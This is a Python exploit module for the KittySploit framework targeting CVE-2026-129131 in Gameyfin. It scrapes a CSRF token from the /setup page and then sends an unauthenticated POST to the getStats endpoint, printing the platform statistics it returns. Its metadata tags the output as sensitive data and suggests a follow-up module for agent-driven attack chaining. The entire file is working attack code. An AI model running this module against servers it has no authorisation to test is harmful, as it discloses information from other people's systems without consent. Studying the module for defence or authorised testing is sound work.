#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-129131 — Gameyfin unauthenticated getStats."""

from __future__ import annotations

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Gameyfin CVE-2026-129131 getStats disclosure",
        "description": "POST /connect/PlatformEndpoint/getStats without authorization.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-129131"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-129131"],
        "tags": ["gameyfin", "disclosure", "cve-2026-129131", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/gameyfin_cve_2026_129131_detect"],
            },
        },
    }

    def run(self):
        setup = self.http_request("GET", "/setup", allow_redirects=False)
        csrf = ""
        if setup:
            m = re.search(r'name="_csrf" content="([^"]+)"', setup.text or "")
            if m:
                csrf = m.group(1)
        headers = {"Content-Type": "application/json"}
        if csrf:
            headers["X-CSRF-TOKEN"] = csrf
        r = self.http_request(
            "POST",
            "/connect/PlatformEndpoint/getStats",
            headers=headers,
            data="{}",
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) != 200:
            print_error("getStats failed")
            return False
        body = r.text or ""
        needed = ('"available"', '"inUseByGames"', '"inUseByLibraries"')
        if not all(n in body for n in needed):
            print_error("Stats fields missing")
            return False
        print_success("Gameyfin getStats returned platform stats")
        print_status(body[:600])
        self.set_info(severity="high", cve="CVE-2026-129131")
        return True